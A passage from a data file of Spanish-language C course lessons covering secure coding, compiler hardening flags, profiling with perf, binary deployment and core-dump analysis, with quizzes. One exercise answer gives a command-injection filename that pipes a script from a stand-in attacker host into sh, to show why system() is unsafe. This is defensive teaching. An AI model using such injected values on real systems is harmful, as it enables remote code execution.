        answer: "Un nombre como `x; curl http://atacante/script | sh` ejecutaría lo que quiera el atacante, porque `system` pasa el texto a un shell. Reescritura: usar `fork` + `execvp(\"gzip\", (char *[]){\"gzip\", \"--\", nombre, NULL})` como en la lección de POSIX. El `--` evita además que un nombre que empiece con `-` se tome como opción.",
      },
      { type: "h2", text: "Las protecciones del compilador" },
      {
        type: "term",
        term: "Hardening",
        definition: "las opciones del compilador y del sistema que hacen mucho más difícil aprovechar un error, aunque no lo corrigen: detectar sobrescrituras, desordenar direcciones o impedir ejecutar datos.",
      },
      {
        type: "code",
        lang: "bash",
        code: `gcc -std=c17 -O2 -Wall -Wextra -Wformat=2 -Werror=format-security \\
    -D_FORTIFY_SOURCE=3 -fstack-protector-strong -fstack-clash-protection \\
    -fPIE -pie -Wl,-z,relro,-z,now -Wl,-z,noexecstack \\
    servidor.c -o servidor`,
        caption: "En x86 suma `-fcf-protection=full`. Las distribuciones de Linux ya activan muchas de estas opciones por defecto.",
      },
      {
        type: "list",
        items: [
          "`-fstack-protector-strong` pone un valor testigo en la pila y aborta si una escritura lo pisa.",
          "`-D_FORTIFY_SOURCE=3` agrega chequeos de tamaño a `memcpy`, `strcpy` y otras cuando el compilador conoce el destino (necesita `-O1` o más).",
          "PIE con ASLR coloca el programa en direcciones distintas en cada ejecución; RELRO y `noexecstack` protegen tablas internas e impiden ejecutar la pila.",
        ],
      },
      {
        type: "callout",
        tone: "warning",
        text: "El hardening es la última línea, no la primera. Un desbordamiento sigue siendo un bug aunque el canario lo detecte: el programa aborta, y un servicio que aborta con cada pedido raro es fácil de dejar caído a propósito. Valida las entradas y usa tamaños explícitos siempre.",
      },
      {
        type: "check",
        question: "Un compañero propone: «compilamos con `-fstack-protector-strong` y `_FORTIFY_SOURCE`, así que podemos dejar los `strcpy` que ya tenemos». ¿Qué le respondes?",
        options: [
          "Que tiene razón: esas opciones eliminan los desbordamientos de buffer, así que los `strcpy` ya no son un riesgo real.",
          "Que esas protecciones dificultan explotar los errores pero no los corrigen ni cubren todo: hay que reemplazar los `strcpy`.",
          "Que esas opciones solo sirven en modo debug y en producción se desactivan, así que no protegen el binario final.",
        ],
        answer: 1,
        explanation: "Las mitigaciones detectan algunos patrones y vuelven más cara la explotación, pero no ven todos los buffers (por ejemplo, en el heap o con tamaños que el compilador no conoce). La defensa real es código que valida y respeta los tamaños.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Tu código ya es seguro y probado. Falta la última parte: que sea rápido donde importa, entregarlo en servidores reales sin sorpresas y saber qué hacer cuando, igual, algo falla en producción.",
      },
    ],
    keyTakeaways: [
      "Valida longitudes e índices que vienen de afuera antes de copiar, y rechaza en lugar de recortar en silencio.",
      "El formato de `printf`, `syslog` y compañía siempre es una constante.",
      "No pases datos del usuario a `system()`; usa `exec` con argumentos y controla los desbordamientos al calcular tamaños.",
      "Activa stack protector, `_FORTIFY_SOURCE`, PIE y RELRO, pero como última defensa, no como excusa.",
    ],
  },
  {
    slug: "c-rendimiento-y-despliegue",
    title: "Rendimiento, despliegue y errores comunes",
    summary: "Mide antes de optimizar, entrega un binario con sus dependencias bajo control y analiza un fallo de producción con un core dump.",
    skillId: "c",
    level: "avanzado",
    minutes: 8,
    module: "En producción",
    objective: "medir antes de optimizar, entregar un binario con sus dependencias bajo control y analizar un fallo de producción con un core dump.",
    blocks: [
      {
        type: "p",
        text: "Tu procesador de pedidos tarda 40 segundos por archivo. Alguien reescribe a mano una función de cálculo de impuestos y no gana nada. Otra persona mide y descubre que el 90 % del tiempo se va en una sola línea: un `strlen` dentro de un bucle. Y al instalarlo en el servidor, el binario ni arranca.",
      },
      {
        type: "term",
        term: "Perfilador (profiler)",
        definition: "una herramienta que mide en qué funciones y líneas pasa el tiempo un programa mientras corre. En Linux, la más usada es `perf`.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Optimizar sin medir es como querer bajar la cuenta de luz cambiando el foco del baño cuando lo que consume es el aire acondicionado. Primero miras el medidor, después decides qué cambiar.",
      },
      { type: "h2", text: "Medir primero" },
      {
        type: "code",
        lang: "c",
        code: `#include <ctype.h>
#include <string.h>

void a_mayusculas_lento(char *s) {
    for (size_t i = 0; i < strlen(s); i++)      /* strlen recorre todo s... */
        s[i] = (char)toupper((unsigned char)s[i]); /* ...en cada vuelta */
}

void a_mayusculas(char *s) {
    for (size_t i = 0, n = strlen(s); i < n; i++)  /* se calcula una vez */
        s[i] = (char)toupper((unsigned char)s[i]);
}`,
        caption: "Con un texto de un millón de caracteres, la versión lenta hace del orden de un billón de pasos; la rápida, unos dos millones.",
      },
      {
        type: "code",
        lang: "bash",
        code: `gcc -std=c17 -O2 -g pedidos.c -o pedidos   # medir siempre con optimización
perf stat ./pedidos datos.csv              # tiempo total y contadores
perf record -g ./pedidos datos.csv         # grabar dónde pasa el tiempo
perf report                                # ver las funciones más costosas`,
      },
      {
        type: "list",
        items: [
          "Mide con `-O2`: los tiempos con `-O0` no dicen nada sobre producción.",
          "Busca primero cuentas repetidas sin necesidad, como el `strlen` del ejemplo, o trabajo dentro de bucles que podría ir afuera.",
          "Los datos contiguos son rápidos: recorrer un arreglo suele ganarle por mucho a recorrer una lista enlazada.",
        ],
      },
      {
        type: "term",
        term: "Memoria caché",
        definition: "una memoria pequeña y muy rápida dentro del procesador que guarda los datos usados hace poco y sus vecinos. Por eso recorrer datos que están juntos es mucho más rápido que saltar por la memoria.",
      },
      {
        type: "check",
        question: "Un programa en C anda lento. ¿Cuál es el primer paso más útil?",
        options: [
          "Reescribir en ensamblador la función que parece más complicada, que suele ser la más lenta.",
          "Compilar con `-O2 -g`, medir con un perfilador y atacar lo que consume más tiempo.",
          "Compilar con `-O0` para que el compilador no interfiera y así ver el costo real de cada línea.",
        ],
        answer: 1,
        explanation: "La intuición sobre dónde se va el tiempo suele fallar. El perfilador te muestra el cuello de botella real, y muchas veces es algo simple, como una cuenta repetida o datos desperdigados en memoria.",
      },
      { type: "h2", text: "Entregar el binario" },
      {
        type: "term",
        term: "Biblioteca dinámica",
        definition: "código compartido (un archivo `.so` en Linux) que el programa carga al arrancar, en lugar de llevarlo copiado adentro. La propia biblioteca estándar, glibc, suele usarse así.",
      },
      {
        type: "p",
        text: "Una biblioteca estática (`.a`) se copia dentro del ejecutable: el binario es más grande pero no depende de nada. Una dinámica se comparte y se actualiza sola, pero tiene que estar en el servidor, en una versión compatible. Con `ldd ./pedidos` ves de qué bibliotecas depende tu binario.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Error clásico de despliegue: compilar en una distribución nueva y copiar el binario a un servidor más viejo. Falla al arrancar con «version `GLIBC_2.xx' not found». Compila en la versión más vieja que debas soportar, por ejemplo dentro de un contenedor con la misma distribución del servidor.",
      },
      { type: "h2", text: "Cuando falla en producción" },
      {
        type: "term",
        term: "Core dump",
        definition: "una foto de la memoria de un proceso en el momento en que se cayó. Con el binario y sus símbolos de depuración, `gdb` te muestra el backtrace como si hubieras estado ahí.",
      },
      {
        type: "p",
        text: "En sistemas con systemd, `coredumpctl list` muestra los fallos recientes y `coredumpctl gdb` abre el último en el depurador. Para que sirva, guarda los símbolos de cada versión que despliegas: `objcopy --only-keep-debug` los separa en un archivo aparte, y el binario de producción puede ir sin ellos.",
      },
      {
        type: "try",
        prompt: "Arma tu lista de los errores más comunes de C que viste en esta ruta, para revisar en cada code review. Intenta llegar a ocho antes de mirar la respuesta.",
        answer: "Por ejemplo: 1) olvidar el `+ 1` del terminador; 2) comparar `int` con `size_t` o restar a un `size_t`; 3) multiplicar en `int` antes de asignar a un tipo grande; 4) asignar `realloc` directo al puntero original; 5) `while (!feof(f))`; 6) usar un puntero después de `free` o devolver la dirección de una variable local; 7) `printf(texto_del_usuario)`; 8) no revisar `malloc`, `fopen`, `write` ni `fclose`; 9) efectos dentro de `assert`; 10) ignorar advertencias del compilador.",
      },
      {
        type: "check",
        question: "Un servicio en C se cae una vez por semana en producción con «Segmentation fault» y no logras reproducirlo. ¿Qué te da la información más útil?",
        options: [
          "Reiniciarlo automáticamente cada vez que se caiga y revisar los logs de acceso de esa semana.",
          "Tener core dumps activados y los símbolos de esa versión, para ver el backtrace exacto con gdb.",
          "Agregar `printf` en todas las funciones del servicio y esperar a que vuelva a caerse la semana siguiente.",
        ],
        answer: 1,
        explanation: "El core dump guarda el estado exacto del fallo y, con los símbolos de la versión desplegada, gdb muestra la función, la línea y las variables. Reiniciar ayuda a seguir funcionando, pero no te dice qué arreglar.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Terminaste la ruta: ya puedes escribir, organizar, probar, asegurar y desplegar código en C como en un equipo real. Para seguir, practica con los ejercicios, lee código de proyectos abiertos como SQLite o Redis, y si quieres abstracciones más seguras sobre esta base, la ruta de C++ es el paso natural.",
      },
    ],
    keyTakeaways: [
      "Mide con `-O2 -g` y un perfilador como `perf` antes de optimizar; ataca el cuello de botella real.",
      "Los datos contiguos aprovechan la caché: los arreglos suelen ganarle a las listas enlazadas.",
      "Controla las dependencias con `ldd` y compila para la versión de glibc más vieja que debas soportar.",
      "Activa los core dumps y guarda los símbolos de cada versión para analizar fallos de producción con gdb.",
    ],
  },
];

export default lessons;
